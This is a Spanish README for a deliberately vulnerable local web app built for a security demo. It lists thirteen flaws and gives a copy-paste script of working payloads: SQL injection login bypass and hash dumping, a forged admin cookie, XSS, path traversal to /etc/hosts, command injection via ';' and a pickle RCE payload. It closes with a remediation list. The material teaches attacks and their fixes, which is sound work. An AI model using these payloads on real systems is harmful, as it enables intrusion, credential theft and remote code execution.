# vulndemo

App web **deliberadamente vulnerable** para una demo de seguridad / hackday.
Un solo fichero Python, sin dependencias, sin build, sin base de datos externa.

> ⚠️ Todo aquí está roto a propósito. No reutilizar nada de este código.
> Escucha solo en `127.0.0.1` y no debe desplegarse en ningún sitio.

## Arrancar

```bash
python3 app.py            # http://127.0.0.1:8099
PORT=9000 python3 app.py  # otro puerto
```

La base de datos `vulndemo.db` se crea sola al arrancar (SQLite, stdlib).
`GET /reset` la vuelve a sembrar en cualquier momento.

Credenciales sembradas: `admin / sunshine`, `alice / alice123`, `bob / hunter2`.

## Vulnerabilidades (numeradas igual en `app.py`)

- **VULN 01** SQL injection en el login (`POST /login`) — bypass de autenticación.
- **VULN 02** SQL injection en la búsqueda (`GET /search?q=`) — `UNION` sobre `users`.
- **VULN 03** SQL injection en el id de nota (`GET /note?id=`) — parámetro numérico crudo.
- **VULN 04** Sesión falsa: la cookie `auth` es `base64("usuario:rol")` sin firmar y el servidor confía en el rol.
- **VULN 05** IDOR: cualquier nota privada se lee cambiando el `id`.
- **VULN 06** XSS reflejado en `/search?q=`.
- **VULN 07** XSS almacenado en las notas (`POST /note`).
- **VULN 08** Path traversal en `/download?file=`.
- **VULN 09** Command injection en `/ping?host=` (`shell=True`).
- **VULN 10** Deserialización insegura en `/import?data=` (`pickle.loads`) → **RCE**.
- **VULN 11** MD5 sin sal para passwords y `SECRET_KEY` hardcodeada en el repo.
- **VULN 12** Acciones destructivas sin auth ni CSRF (`GET /reset`, `POST /note`).
- **VULN 13** Fuga de información: `/admin` muestra hashes, secretos y variables de entorno; los errores SQL se devuelven al cliente.

## Guion de demo (copiar y pegar)

**1. SQLi — entrar como admin sin saber la password**

```bash
curl -s -i -X POST http://127.0.0.1:8099/login \
  --data-urlencode "username=admin' -- " \
  --data-urlencode "password=loquesea" | grep -i "set-cookie"
```

**2. SQLi con UNION — volcar hashes desde la búsqueda**

```bash
curl -s --get http://127.0.0.1:8099/search \
  --data-urlencode "q=' UNION SELECT id,username,password,role,email FROM users -- "
```

**3. Cookie forjada — rol admin sin login**

```bash
curl -s -H "Cookie: auth=$(printf 'alice:admin' | base64)" \
  http://127.0.0.1:8099/admin | grep -o 'md5(password)\|AKIA-[A-Z0-9-]*'
```

**4. IDOR — leer las notas privadas**

```bash
curl -s "http://127.0.0.1:8099/note?id=3" | grep -i "NO COMPARTIR"
curl -s "http://127.0.0.1:8099/note?id=4" | grep -i "Diario"
```

**5. XSS reflejado y almacenado**

```bash
curl -s --get http://127.0.0.1:8099/search --data-urlencode 'q=<script>alert(document.cookie)</script>'
curl -s -X POST http://127.0.0.1:8099/note \
  --data-urlencode 'title=hola' \
  --data-urlencode 'body=<img src=x onerror=alert(document.cookie)>'
```

**6. Path traversal — leer fuera de public/**

```bash
curl -s --get http://127.0.0.1:8099/download --data-urlencode "file=/etc/hosts"
curl -s --get http://127.0.0.1:8099/download --data-urlencode "file=../../../../../etc/hosts"
```

La ruta absoluta funciona siempre; la relativa necesita tantos `../` como
niveles haya entre `public/` y `/` (aquí, cinco).

**7. Command injection — ejecutar comandos en el servidor**

```bash
curl -s --get http://127.0.0.1:8099/ping --data-urlencode "host=127.0.0.1; id"
curl -s --get http://127.0.0.1:8099/ping --data-urlencode "host=127.0.0.1; uname -a"
```

**8. Pickle — RCE con una URL**

```bash
PAYLOAD=$(python3 - <<'EOF'
import base64, pickle, subprocess
class Pwn:
    def __reduce__(self):
        return (subprocess.check_output, (["id"],))
print(base64.b64encode(pickle.dumps(Pwn())).decode())
EOF
)
curl -s --get http://127.0.0.1:8099/import --data-urlencode "data=$PAYLOAD"
```

El servidor ejecuta `id` al deserializar y devuelve la salida. En una demo real,
cambia el comando por cualquiera. Ese es el punto: el servidor obedece.

## Todo de golpe

```bash
./demo.sh                # contra http://127.0.0.1:8099
./demo.sh http://localhost:9000
```

Recorre los ocho exploits en orden e imprime la prueba de cada uno.
Al final llama a `/reset`, así que puedes repetirlo cuantas veces quieras.

## Contrapunto: cómo se arregla

Útil para cerrar la charla: cada VULN tiene un arreglo de una línea.

- Consultas parametrizadas (`?` + tupla) en vez de f-strings.
- Cookies firmadas (`hmac`/`itsdangerous`) o sesión en servidor; rol desde la BD.
- Comprobar propiedad de la fila antes de devolverla.
- Escapar la salida (`html.escape`) y añadir `Content-Security-Policy`.
- `os.path.realpath` + `startswith(PUBLIC_DIR)`.
- `subprocess.run([...], shell=False)`.
- Nunca `pickle` con datos de fuera: usa JSON.
- `hashlib.scrypt` / argon2 / bcrypt, y secretos fuera del repo.
- Auth + token CSRF + `POST` en las acciones que mutan estado.

## Ficheros

- `app.py` — la app entera (rutas, SQL, HTML).
- `demo.sh` — lanza todos los exploits y enseña la prueba de cada uno.
- `public/welcome.txt` — carnaza para el path traversal.
- `README.md` — esto.
- `vulndemo.db` — SQLite, se genera al arrancar (ignorado por git).
